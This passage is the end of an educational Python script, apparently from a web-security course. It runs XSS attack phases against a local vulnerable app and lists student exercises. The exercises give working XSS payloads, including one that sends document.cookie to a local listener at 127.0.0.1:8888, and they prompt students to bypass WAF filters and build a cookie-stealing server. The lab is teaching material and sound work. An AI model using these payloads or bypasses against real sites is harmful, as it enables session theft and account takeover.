        print("  [!] Start the vulnerable app and try again.")
        print_prevention_guide()
        return
    
    # ── Phase 2: Reflected XSS ──
    attacker.test_reflected_xss()
    
    # ── Phase 3: Stored XSS ──
    attacker.test_stored_xss()
    
    # ── Phase 4: Cookie theft walkthrough ──
    attacker.demo_cookie_theft_chain()
    
    # ── Phase 5: Context testing ──
    attacker.test_context_injection()
    
    # ── Results ──
    attacker.print_results()
    
    # ── Prevention guide ──
    print_prevention_guide()
    
    # ── Student exercises ──
    print(f"\n{'═' * 60}")
    print(f"  🎓 STUDENT EXERCISES")
    print(f"{'═' * 60}")
    print("""
    HANDS-ON EXERCISES (do these in order):

    ✏️  Exercise 1 — Manual Reflected XSS (Browser)
        1. Open Firefox → http://127.0.0.1:5000
        2. Login as admin/admin123
        3. Go to Search, type: <script>alert('XSS')</script>
        4. Did you see an alert box? → That's reflected XSS!
        5. Try: <img src=x onerror=alert(document.cookie)>
        6. Screenshot the alert — this is your proof for a pentest report.

    ✏️  Exercise 2 — Manual Stored XSS (Browser)
        1. Go to Messages
        2. Send a message to User ID 1 with body:
           <script>alert('Stored XSS!')</script>
        3. Refresh the messages page — alert fires again!
        4. Open a PRIVATE/INCOGNITO window, login as john/password123
        5. Send john a message with XSS payload from the admin account
        6. Login as john → view messages → XSS fires in john's browser!

    ✏️  Exercise 3 — Cookie Theft Simulation
        1. In one terminal: python3 -m http.server 8888
        2. Send a stored XSS message with body:
           <script>new Image().src='http://127.0.0.1:8888/steal?c='+document.cookie</script>
        3. View the messages page in your browser
        4. Check the terminal running the HTTP server
        5. You should see a GET request with the session cookie!

    ✏️  Exercise 4 — Write Your Own Filter Bypass
        The basic <script> tag is too obvious. Real WAFs block it.
        Can you get alert(1) to execute using:
        a) Only <img> tags?
        b) Only <svg> tags?
        c) Without using the word "script" at all?
        d) Using HTML entity encoding?

    ✏️  Exercise 5 — Write a Prevention Script
        Create a Python function that:
        a) Takes user input as a string
        b) Escapes ALL HTML special characters (< > " ' &)
        c) Detects common XSS patterns and blocks them
        d) Returns the sanitized string
        Test it with every payload in the XSS_PAYLOADS dictionary above.

    ✏️  Exercise 6 — Compare Vulnerable vs Secure App
        Open 08_vulnerable_app.py and 15_secure_app.py side by side.
        For the /messages endpoint, identify:
        a) What makes the vulnerable version vulnerable? (hint: | safe)
        b) What does the secure version do differently?
        c) Could you still exploit the secure version? Why or why not?

    BONUS — Advanced:
    ✏️  Exercise 7 — Build a Cookie Stealing Server
        Write a Python script that:
        a) Starts an HTTP server on port 8888
        b) Logs every incoming request to a file
        c) Extracts and displays stolen cookies
        d) Saves them in a SQLite database with timestamps
        (This teaches you how attackers set up C2-style listeners)

    ✏️  Exercise 8 — DOM-Based XSS Research
        Research DOM-based XSS and explain:
        a) How is it different from Reflected and Stored XSS?
        b) Why can't a server-side WAF detect it?
        c) What JavaScript sinks are dangerous? (innerHTML, eval, etc.)
        d) Write an example of DOM-based XSS using window.location.hash
    """)


if __name__ == "__main__":
    main()
